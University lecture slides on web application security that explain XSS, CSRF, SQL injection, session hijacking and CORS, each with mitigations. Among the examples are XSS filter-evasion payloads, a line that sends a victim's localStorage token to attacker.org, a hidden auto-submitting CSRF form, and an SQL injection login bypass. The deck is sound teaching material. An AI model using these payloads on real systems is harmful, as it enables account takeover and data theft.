# WEB APPLICATION SECURITY

Luigi Libero Lucio Starace, PhD 

luigiliberolucio.starace@unina. 

https://luistar.github.io; https://squids.unina.i 

https://www.docenti.unina.it/luigiliberolucio.stara 

## WEB APPLICATION SECURITY

• Web Apps play a crucial role in modern business and communicati 

• Securing them is essential to prevent unauthorized access, data breaches, and other malicious activities 

• Web App Security refers to the measures and practices implemented protect web applications from security threat 

• The goal of web application security is to ensure the confidentiality, integrity, and availabilityof both the application and the data handles. 

## WEB APPLICATION SECURITY

## • Security in Web Apps needs to be handledat differentlevels

## • Network-level Security

• Concernedwith the communicationbetweenthe Web App and the Intern 

• Focuses on data encryption(HTTPS), firewalls filtering malicious HTTP requests, Monitoring and Logging to detect suspicious patterns, … 

## • Application-level Security

• Concernedwith security measures implementedwithingthe Web Ap 

• Focuses on Authentication and Authorization, Input Validationto ensuredata integrity, Session Management, ensuring data confidentiality, … 

## NETWORK-LEVEL

• Focuses on protecting communication channels an infrastructure 

• Protects against attacks targeting the network layer (e.g sniffing, MitM, … 

• Examples: filtering invalid HTTP requests or blocking DDoS attacks with a Firewall, properl encrypting traffic 

## APPLICATION-LEVEL

• Focuses on internalmechanisms and functionalitiesof the We App 

• Mitigates risks associated with the applicationitself 

Attacks may be concealed within valid HTTP requests and exploit vulnerabilitiesin the way the Ap is implementedto achieve malicious goals! 

## WEB APPLICATION SECURITY

• Network-level security is a topic for the Computer Networks / Netwo Security courses. 

• In the Web Technologies course, we are concernedwith howto design and developmodernweb apps. 

• Wewill thereforefocus only on Application-level security, and make sure thatthe applicationwe developdo not containvulnerabilities! 

• Wewill also explorethe key security mechanisms implementedin modernweb browsers (e.g.:, CORS), so we know howto work with them 

## HOW BAD IS THE SITUATION?

• Quitebad… 

• A significant numberof web apps is affected by at least one vulnerabilit 

• The OWASP (Open Worldwid Application Security Project) is a non-profit organizationthat collects vulnerabilitydata and publishes periodicreports on the most prevalentvulnerabilityclasses (OWASP Top 10) 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/957479a67a42be66736fbfea56f65f3dd4d95236c1525ef6bf45e54aca654e66.jpg)


## COMMON WEB APP VULNERABILITIES

In the remainingslides, we will focus on a (small) subset of vulnerabilies, thatoccur frequentlyin web applications, can cause veryserious damage, and can be easily mitigatedor prevented! 

• Cross -site Scripting (XSS ) 

• Cross-site Request Forgery(XSRF or CSRF) 

• SQL Injections 

• Session Attacks (Session Hijacking) 

• Insufficient Input Validationleading to attacks on data integrity 

## SUBJECT SYSTEMS

• Wewill also demonstratethese attacks on real web applications and with a modernweb browser 

• For some attacks, we will use the OWASP Juice-shop web app 

• Modernweb app 

• Angular frontend 

• Express backend with Sequelize (and more) 

• For others, we will use the Express To-do List traditionalweb app we developedback in Lecture 14 

• Traditionalweb app implementedusing Express 

## CROSS-SITE SCRIPTING

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/a25b4b95d1417d2a62ab78f78874f8f769587a1afd654107f6bb7a7d88defc69.jpg)


## CROSS-SITE SCRIPTING (XSS)

• XSS attacks aim at injecting malicious client-side code into otherwise trustedwebsites 

• The attacker exploits flaws in the web app to send malicious client-side code to otherusers 

• The flaws thatenablesuch attacks occur whena web app displays untrustedinput (e.g.: coming from users) withoutpropervalidationor escaping (encoding) 

## PERFORMING AN XSS ATTACK

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/d90a89aaecfe57f15b930024e65c6bc23b71c823ddc51197ca4d752d97c338ff.jpg)


## PERFORMING AN XSS ATTACK

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/1739eae3431d983d58e6ae7750511dfa0d55efbdf207f475e83fceb57a9773af.jpg)


## XSS: CONSEQUENCES

• Injectedclient-side code is executedby the browser as if it were trustedcode (it’s indistinguishablefrom the legit JS!) 

• Users can be attacked by simply clicking on a malicious link 

• Click <a href="https%3A%2F%2Flegit.app%3Fq%3D%3Cscript%3E alert%28%22XSS%22%29%3C%2Fscript%3E">here</a> 

• It can do everythingtrustedJavaScript can 

• Access and manipulatecookies (e.g.: session ids!) 

• Access localStorage and sessionStorage (e.g.: tokens or otherprivate data!) 

• Manipulatethe web page (e.g.: alter links, forms, add content) 

• Performactions (e.g.: generate click events, submit forms as the user, …) 

## MITIGATING XSS VULNERABILITIES

• User input thatis displayed in web pages should be treatedvery carefully and sanitized 

• Wemay apply filters on input dat 

• E.g.: removeoccurrences of «<script>» and «</script>», or removeany occurrenceof «<» and «>» 

• Seems reasonableenough? 

• Well, XSS payloads can be way more tricky thanthat, and dedicated filter evasion techniques exist! 

## XSS ATTACK WITH FILTER EVASION

OWASP Web Tech & Juice Shop 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/27dd3b41528e6725fe92a031d7275738c63234d08f5679eab64949e8bf39a993.jpg)


Search Results - Book 

## XSS ATTACK WITH FILTER EVASION

## • Oh no! Ouroriginal payload is filtered!

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/adc6f3ecf36d0f5c195f1488fc29e29f908ca2f2866450b74fde49937cb28984.jpg)


## XSS FILTER EVASION

There’s otherways to inject JavaScript code! 

• <iframe src="javascript:alert('XSS')"> 

• <iframe src="jav ascript:alert('XSS')"> //tab char 

```html
- <iframe src="jav&#x09;ascript:alert('XSS')"> 
```

• <img src=x onerror="&#0000106&#0000097&#0000118&#0000097 &#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#000 0058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040& #0000039&#0000088&#0000083&#0000083&#0000039&#0000041"> 

• Check out the OWASP website for a filter evasion cheatsheet 

## XSS ATTACK WITH FILTER EVASION

## • Still, we can inject JavaScript code into the page!

OWASP Web Tech & Juice Shop 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/4c50570d115b65955e28696f407e12de55c7be69297a482ed90ce56a553d6766.jpg)


No results found Try adjusting your search to find what you're looking for. 

## XSS: LEAKING A PRIVATE TOKEN

• Accessing the API Token or the session cookie is fun, but an attacker can’t do much withoutgetting it out of the victim’s browser 

• Several ways to do that: 

• Redirectthe window (or an iframe) to malicious URL 

• Add an image whose source is the malicious URL (blocked by some modern browsers) 

• Load a stylesheet whose href is a malicious URL 

• <iframe src="javascript:window.location.href = `https://attacker.org?token=${localStorage.getItem('token')}`"> </iframe> 

## MITIGATING XSS VULNERABILITIES

• Do not rely only on filtering approaches unless absolutelynecessary 

• The best way to address the problemis to properlyescape (sanitize) inputs wheninserting themintothe web pages 

• Convertdangerouscharacters $( \ e . \ 9 . ; < , > , " , \ldots )$ ) to harmless HTMLEntities 

• Dedicatedsolutions exist in most frameworks/programming languages 

• Dedicatedlibraries can be used, e.g.: sanitize for Node.js 

<script>alert("XSS")</script> 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/ac8f1912c2cc82c2d7c2239a3ad26765676de7c1a75b84ebd15c3310e56cf2a2.jpg)


&lt;script&gt;alert(&quot;XSS&quot;)&lt;/script&gt; 

Search Results - <script>alert("XSS")</script> 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/0957867ed3542574529d7bf4e1de6581f1434662c5821bce0089263c734d2105.jpg)


## ANGULAR XSS SECURITY MODEL

• Angularautomaticallysanitizes all untrusteddata thatis boundor interpolatedin a template 

• By default, all data is untrusted 

• You can explicitly mark some data as trustedusing the DomSanitizer 

• DomSanitizerinclude metods such as • bypassSecurityTrustHtml(value: string): SafeHtml 

• These methods can mark data as trusted in specific context bypassing the default security mechanism 

• Of course, they must be used with cautio 

## FIXING THE XSS IN THE WEB TECH SHOP

```txt
filterTable () {
    let queryParam: string = this.route.snapshot.queryParams.q
    if (queryParam) {
    queryParam = queryParam.trim()
    this.dataSource.filter = queryParam.toLowerCase()
    - this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
    + this.searchValue = queryParam
    /* other code omitted for brevity */
    }
} 
```

## CROSS-SITE REQUEST FORGERY

## CROSS-SITE REQUEST FORGERY (CSRF/XSRF)

• These attacks aim at forcing an end-user to executeunintendedactions on a web applicationtheyare currentlyauthenticatedon 

• Unintendedactions may include state-changing operationssuch as transferringfunds, changing the email associated with an account, 

• If the victim is a user with administrationprivileges, the attack can result in compromisingthe entireweb application 

## CSRF ATTACKS: DYNAMICS

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/019a01460e4f6ca85a94169707da33178c08561968eaa5a8d5f3c1b8632447cf.jpg)


POST /login usr=Gavinelli&pwd=RobotFriend 

200 OK Set-Cookie sid=xYs…z76 

POST /transfer Cookie sid=xYs…z76 to=Gabonzo&amount=100.00 

200 OK 

Target Web App 

(Bank) 

Victim 

Malicious Web App 

❶ User clicks on a malicious link from the browser theyare currentlylogged-in 

POST /transfer to=EvilZampurian&amount=999.99 

+ Cookie sid=xYs…z76 

The malicious page submits a form to the legit web app, as if the user was tryingto performa bank transfer to the attacker 

❸ The victim’s browser notices that the request is going to the legit app, and sends the authcookie back 

## CSRF ATTACKS: EXAMPLE

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <title>Totally not evil page!</title>
</head>
<body>
    <h1>Oops, this website is currently down. Check back soon.</h1>
    <form style="display:none;" method="POST" action="https://bank.com/transfer">
    <input type="text" name="to" value="EvilZampurian">
    <input type="number" name="amount" value="999.99">
    <input type="submit" id="submit" value="submit">
    </form>
    <script>
    document.getElementById("submit").click();
    </script>
</body>
</html> 
```

## CSRF ATTACK: EXAMPLE ON TO-DO LIST

• The To-do List web app we built using Express is vulnerableto CSRF! 

• Let’s create a web page thatexploits that vulnerabilityto add arbitraryto-do items to the todo list of an unawareuser! 

• Will the lecturerbe able to hack the sophisticated Express To-do List App? 

## • Live demo time!

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/24f78bc7d232c031f775691a93fb1eb08a94ed2f8799e1d5fe515bf02c5601ba.jpg)


## MITIGATING CSRF ATTACKS

• The best way to mitigate CSRF vulnerabilitiesis to use a token-based approach(i.e., synchronizertoken pattern) 

• Idea: 

• Web App generatesa session-specific CSRF token, and saves it in the Session 

• The CSRF token is included, in a hiddenfield, in the sensitive forms 

• Uponsubmission, the CSRF token is transferredagain to the web ap 

• The web app verifies thatthe CSRF token receivedwith the form is the same as the one it generatedand saved in the currentsession 

• An attacker won’tbe able to guess the CSRF token! 

• Providedno XSS vulnerabilitiesexist! 

• Providedthe CSRF tokens are not predicatable! 

<table><tr><td>Key</td><td>Value</td></tr><tr><td>csrf</td><td>D64#a</td></tr><tr><td>usename</td><td>gabonzo</td></tr></table>

## MITIGATING CSRF ATTACKS: EXAMPLE

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <title>Bank.com | Safest Bank Around</title>
</head>
<body>
    <h1>Bank Transfer Page</h1>
    <form method="POST" action="/transfer">
    <input type="text" name="to" value="">
    <input type="number" name="amount" value="">
    <input type="hidden" name="csrf" value="x5è1€">
    <input type="submit" value="submit">
    </form>
    </body>
</html> 
```

## Session data

## Session id: ah5…f435

## Session id: 4f4…ssd2

## IMPLEMENTING CSRF COUNTERMEASURES

• Most frameworks include CSRF protectioncapabilities 

• Manymiddlewares exist for Express (e.g.: tiny-csrf) 

• Angular includes CSRF countermeasure 

• Spring protects POST methodsby defaultwith a token-based mechanism 

• If CSRF protectioncapabilities are available, you should read the documentationand make sure you use themcorrectly! 

• If not, you should still implementCSRF protectionon yourownfor sensitive operations! 

## SQL INJECTIONS

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/dc925e45a07dcd3cdbc0c86800a34b379ce93c666dc206453dbbcf77d78bf57d.jpg)


## SQL INJECTIONS

• SQL Injections consist in injecting malicious code coming from unsanitizeduser inputs into database queries 

• Don’tget fooled by the name: NoSQL database queries can be just as vulnerable 

• These attacks can result in leaking private data, modifying(create, update, delete) database data, access control violations, and in some cases evenarbitrarycode executionon the database server 

## SQL INJECTION VULNERABILITIES

• Suppose the server-side code for user authentication looks like the on shownbelow 

• Requestparametersemail and passwordare directlyinsertedin the SQL query thatis executedon the database 

```txt
models.sequelize.query(`
SELECT * FROM Users
WHERE email = '$${req.body.email || ''}'
AND password = '$${security.hash(req.body.password || '')''
AND deletAt IS NULL`, { model: UserModel, plain: true })
.then((authenticatedUser: { data: User }) => {
    /* user found, handle authentication */
}.catch(err){
    next(err);
} 
```

## SQL INJECTION VULNERABILITIES

• Normally, whena users tries to log in, the intendedvalues are substitutedin the query, withoutalteringits structureand nature 

• The login feature works as intended 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/1b6e2715cedfb41a4ed870a768bd7fc8421e296f30f242808c3238bf8213d599.jpg)


```sql
SELECT *
FROM Users
WHERE email = 'luigi@webtech-sh.op' AND password = 'webtechs!' AND deletedAt IS NULL 
```

## SQL INJECTION VULNERABILITIES

• However, we know thatwe cannot trust user inputs! For a starter, a attackerwouldbe able to login as luigi! 

• Whatif the attackerinserts luigi@webtech-sh.op'-- as the email? 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/8fa549df1902c6268bb3959c107e3167a09c9def8c49eadc1727132f07928eaa.jpg)


```sql
SELECT *
FROM Users
WHERE email = 'luigi@webtech-sh.op' -- AND password = 'dontknowthislol' AND deletedAt IS NULL 
```

Rememberthat«--» start single line commentsin SQL! 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/7c05eb7f57bbbce24b5e0310227927762ed33d494ae453ffae62629d24e92c3f.jpg)


## OBLIGATORY EXPLOITS OF A MOM BY XKCD

HI, THIS IS YOUR SON'S SCHOOL. WE'RE HAVING SOME COMPUTER TROUBLE. 

OH, DEAR - DID HE BREAK SOMETHING? 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/08c2bbf9da0217b3be6508caa2b4499f7fc4635963c428b266315ef0a2f21384.jpg)


DID YOU REALLY NAME YOUR SON Robert'); DROP TABLE Students;--? 

OH.YES. LITTLE BOBBY TABLES, WE CALL HIM. 

WELL, WE'VE LOST THIS YEAR'S STUDENT RECORDS. I HOPE YOU'RE HAPPY. 

AND I HOPE YOU'VE LEARNED TO SANITIZE YOUR DATABASE INPUTS. 

https://xkcd.com/32 

## PREVENTING SQL INJECTIONS

• Use preparedstatementswith parametrizedqueries 

• Use stored procedures 

```typescript
models.sequelize.query(
    SELECT * FROM Users
    WHERE email = $1 AND password = $2 AND deletedAt IS NULL',
    { bind: [ req.body.email, security.hash(req.body.password) ],
    model: models.User, plain: true })
.then((authenticatedUser: { data: User }) => {
    /* user found, handle authentication */
}.catch(err){
    next(err);
} 
```

## SESSION HIJACKING

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/10c163fccd4055f6e53bb4fe092f9e236a30816079d86895df54493b3056ca27.jpg)


Web App vulnerableto XSS attacks 

Attacker 

Victim 

## SESSION HIJACKING

• Attacks aimed at compromisingthe session token 

• Typically performedby stealing a valid token, or by predictingone 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/59fb6adeceef38fd544aa30cab4bdd80817539270c6b10adf6f8378791314ceb.jpg)


![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/e9f32705942d2aaf8238c54630efb402f0a5da66c09c07832af51b1d43b2251f.jpg)


![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/858b0193699ce178fefd4c5bd69bc614cd7fa07f454d7759091f7e731695d867.jpg)


## INSUFFICIENT INPUT VALIDATION

## INPUT VALIDATION

• Properinput validationis a great part of ensuring data integrityin a web application 

• Client-side validationis a great practice for usability • Errors are presentedto the user as soon as possibile 

• However, client-side validationcan also be completelyavoidedby attackers, whocan access and manipulateclient-side code, or generat HTTP requests directly! 

• Validation should alwaysbe performed also on the server-side! 

## EVADING INPUT VALIDATION

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/3d6ec692e18c35fb81b6173fc43298410603c13c0a08196806ee13d629cdf0c5.jpg)


• In the OWASP Web Tech and Juice Shop customers can leave feedbacks to the store 

• The GUI makes sure thatonly rating between1 and 5 can be selected. 

• Will we be able to insert a devastating 0-star rating? 

## EVADING INPUT VALIDATION

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/448cbdf5cb7fa98e6da4059a831442d49e86f45b623c1431ee5f1ffaa801fcf4.jpg)


• Uponinsertinga feedback, we inspect the network requests in the Browser Dev Tool 

• A POST requestto /api/Feedbacks/is sent 

<table><tr><td colspan="7">Inspector Console ↑↓ Network Storage Debugger {} Style Editor &gt;&gt; ... ×</td></tr><tr><td colspan="4">Filter URLs</td><td>[] + 🔗</td><td>Disable Cache</td><td>No Throttling ✦</td></tr><tr><td colspan="7">All HTML CSS JS XHR Fonts Images Media WS Other</td></tr><tr><td>Status</td><td>Method</td><td>Domain</td><td>File</td><td>Initiator</td><td>Type</td><td>Size</td></tr><tr><td>201</td><td>POST localhost:3000</td><td colspan="2">/api/Feedbacks/polyfills.js:1 (xhr)</td><td colspan="2">json</td><td>189 B</td></tr><tr><td>200</td><td>GET localhost:3000</td><td>whoami</td><td>polyfills.js:1 (xhr)</td><td colspan="2">json</td><td>125 B</td></tr><tr><td>6 requests</td><td>728 B / 3.10 kB transferred</td><td colspan="5">Finish: 3.72 min</td></tr><tr><td colspan="7">Headers Cookies Request Response Timings Stack Trace</td></tr><tr><td colspan="7">Filter Request Parameters</td></tr><tr><td colspan="7">JSON Raw</td></tr><tr><td colspan="7">captcha: &quot;80&quot;</td></tr><tr><td colspan="7">captchald: 1</td></tr><tr><td colspan="7">comment: &quot;Example review (**@webtech-sh.op)&quot;</td></tr><tr><td colspan="7">rating: 3</td></tr><tr><td colspan="7">UserId: 2</td></tr></table>

## EVADING INPUT VALIDATION

## • The requestbody is

```json
{
    "UserId": 2,
    "captchaId": 1,
    "captcha": "80",
    "comment": "Example review (***@webtech-sh.op)",
    "rating": 3
} 
```

• Whatif we send a modifiedrequest, with "rating": 0? 

• Wealso can do thatright away from the Browser Dev Tools • Click on “Resend” from the “Headers” details tab of the Reque 

# SECURITY SERVICES PROVIDED BY WEB BROWSERS

## WEB BROWSER SECURITY MODEL

• Modernbrowsers enforce a strict security model to improvesecurity and block some kinds of attacks. 

• As a web developer, you needto be awareof the security mechanisms in place and howto work with them 

• One of such mechanisms is the Same-origin Policy 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/18ee558117578954cce8de4c1d5921defc40831cd4b1c6c17693b772dde122eb.jpg)


## THE SAME-ORIGIN POLICY

• By default, a documentor script is only allowedto interactwith resources from the same origin 

• Same origin means the URL has the same protocol, port, and host 

• Consider the documentat http://store.webtech.com/cat/index.h 

<table><tr><td>URL</td><td>Same-origin</td><td>Reason</td></tr><tr><td>http://store.webtech.com/pages/about.html</td><td>✓</td><td>Only the path differs</td></tr><tr><td>http://store.webtech.com/img/logo.png</td><td>✓</td><td>Only the path differs</td></tr><tr><td>https://store.webtech.com/page.html</td><td>✕</td><td>Different protocol</td></tr><tr><td>http://store.webtech.com:81/dir/page.html</td><td>✕</td><td>Different port (http is port 80 by default)</td></tr><tr><td>http://course.webtech.com/cat/index.html</td><td>✕</td><td>Different host</td></tr></table>

## THE SAME-ORIGIN POLICY

• Even thoughminor differences exist across browsers, the same origin policy generallyapplies to data all fetchedby JavaScript code using fetch() or XMLHttpReques 

• Suppose we have a web page at http://localhost:3001/cors.htmland the Express To-do List App at http://localhost:300 

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/256bbbe9bdee5ab4bfd92df7c99f3f529f4a07a651d68e95bed8c40dd18ffeda.jpg)


## THE SAME-ORIGIN POLICY

```javascript
//in the web page at http://localhost:3001
function doFetch(){
    fetch("http://localhost:3000/").then(data => {
    data.json().then(data => {
    console.log(data)
    })
}).catch(err => {
    console.log(err.message)
});
} 
```

## CROSS-ORIGIN RESOURCE SHARING (CORS)

• Sometimes we needto access contentfrom differentorigins! • And, in fact, we alreadydid so! 

• The Cross-origin Resource Sharing (CORS) mechanism allows a server to «opt-out» of the Same-origin Policy and specify thatits contentcan be accessed also from some origins otherthanits own 

• Server can include specific headers in their responses to declare th the data can be accessed by specific origins 

## CORS: HEADERS

## • CORS is header-based

• The browser attaches an Origin headerto outgoingfetch requests 

• The server can include in its response a Access -Control-Allow-Origin header 

• The value of this headerspecifies whichorigins are allowedto use the data 

• E.g.: Access -Control-Allow-Origin: * means that everyorigin is allowed! 

• E.g.: Access -Control-Allow-Origin: http://localhost:300 

• If no headeris specified, the default is that cross -origin requests are forbidden 

• Browsers check that Access -Control-Allow-Origin headermatches with Origin 

• If so, client code is allowedto access the data 

• Otherwise, the requestis blocked 

## CORS: VISUALIZED

![image](https://cdn-mineru.openxlab.org.cn/result/2026-12-18/92c8ba1a-5d75-47e6-8c80-9380d24ebbd5/dd635bcece67c5343bc8def6d4be37ef15a469d63d21067445a981c99f2f7b4c.jpg)


## REFERENCES (1/2)

• Cross Site Scripting (XSS) Attacks https://owasp.org/www-community/attacks/xss 

• GamifiedXSS practice https://xss-game.appspot.com 

• Cross Site RequestForgery (CSRF) Attacks https://owasp.org/www-community/attacks/csr 

• SQL Injection Attacks https://owasp.org/www-community/attacks/SQL_Injectio 

## REFERENCES (2/2)

• Same-origin Policy https://developer.mozilla.org/en-US/docs/Web/Security/Samorigin_policy 

• Cross-Origin Resource Sharing (CORS) https://developer.mozilla.org/en-US/docs/Web/HTTP/COR 

• Web Application Security Guide (from Wikibooks) https://en.wikibooks.org/wiki/Web_Application_Security_G 